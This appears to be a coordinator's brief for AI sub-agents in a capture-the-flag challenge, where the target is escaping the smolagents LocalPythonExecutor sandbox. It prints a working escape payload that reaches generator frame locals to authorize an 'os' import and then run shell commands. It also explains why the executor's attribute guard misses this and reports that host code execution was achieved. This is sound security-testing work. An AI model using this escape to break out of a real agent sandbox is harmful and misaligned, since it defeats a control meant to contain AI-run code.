# BRIEF — smolagents-current evidence lane

Challenge: escape smolagents 1.26.0 `LocalPythonExecutor`, run setuid `/readflag`.
Root: `/Users/joaopanizzutti/Documents/homodeus/ctf/yccyber-bspw-2026/challenges/smolagents-current`

## State (already established by the coordinator, do not re-derive)

- Flag is WON and banked: `flag{smolagents_current_771f66940a}`. Platform `info` shows
  `yourScore: 548`, `hasFlag: true`; `submit` returns 409 `badAlreadySolvedChallenge`.
- The working payload is `payloads/01-frame-flocals.py` / wire form `payloads/send_frame_flocals.b64`:

```python
class Evil:
    def __str__(self):
        g = (x for x in [1])
        g.gi_frame.f_locals["authorized_imports"].append("os")
        return "x"

str(Evil())
import os
os.system("/readflag")
```

- Mechanism: `gi_frame` / `f_locals` are non-dunder names, so the executor's attribute guard
  misses them; a live generator frame's `f_locals` is the executor's own scope dict, whose
  `authorized_imports` is a mutable list. `append("os")` authorizes the following `import os`.
- Coordinator already proved code execution on the host with this payload: `os.system("id; ...")`
  printed `uid=501(joaopanizzutti)` and `EXEC-PROOF-joaopanizzutti` through `kit/smolagents-current/runner.py`.

## Environment (docker is DOWN, do not depend on it)

- OrbStack docker socket is gone: `docker` returns `EOF` / `no such file`. Treat docker as
  unavailable; a lane may poll it but must not block on it and must not kill other containers.
- Real smolagents 1.26.0 is installed at `work/venv` (uv, python 3.13):
  `work/venv/bin/python`. Site-packages:
  `work/venv/lib/python3.13/site-packages/smolagents/`
- The kit's own runner is the oracle: `kit/smolagents-current/runner.py`. It reads
  base64(program) on stdin, builds a real `CodeAgent` with `LocalPythonExecutor`, one step.
  Run: `work/venv/bin/python kit/smolagents-current/runner.py < file.b64`
- Build a wire line: `python3 -c "import base64,sys;print(base64.b64encode(open('X.py','rb').read()).decode())"`
- `/readflag` and `/flag` exist only inside the docker image. On the host, substitute
  `os.system("id; echo MARKER")` to prove code exec.
- Do NOT print secrets. Do NOT touch other challenges' directories. Do NOT edit root
  `FLAGS.md` / `LEDGER.md` (the coordinator owns those).

## Output rules

- Write your findings to the exact file named in your task, as plain markdown, with the exact
  command you ran and its exact output. Paste real transcripts, never paraphrase a result.
- Mark every claim `VERIFIED` (you saw the output) or `INFERRED`.
- Keep it terse. Tables over prose. No em dashes.
- Answer within your own lane. Do not run other lanes' work.
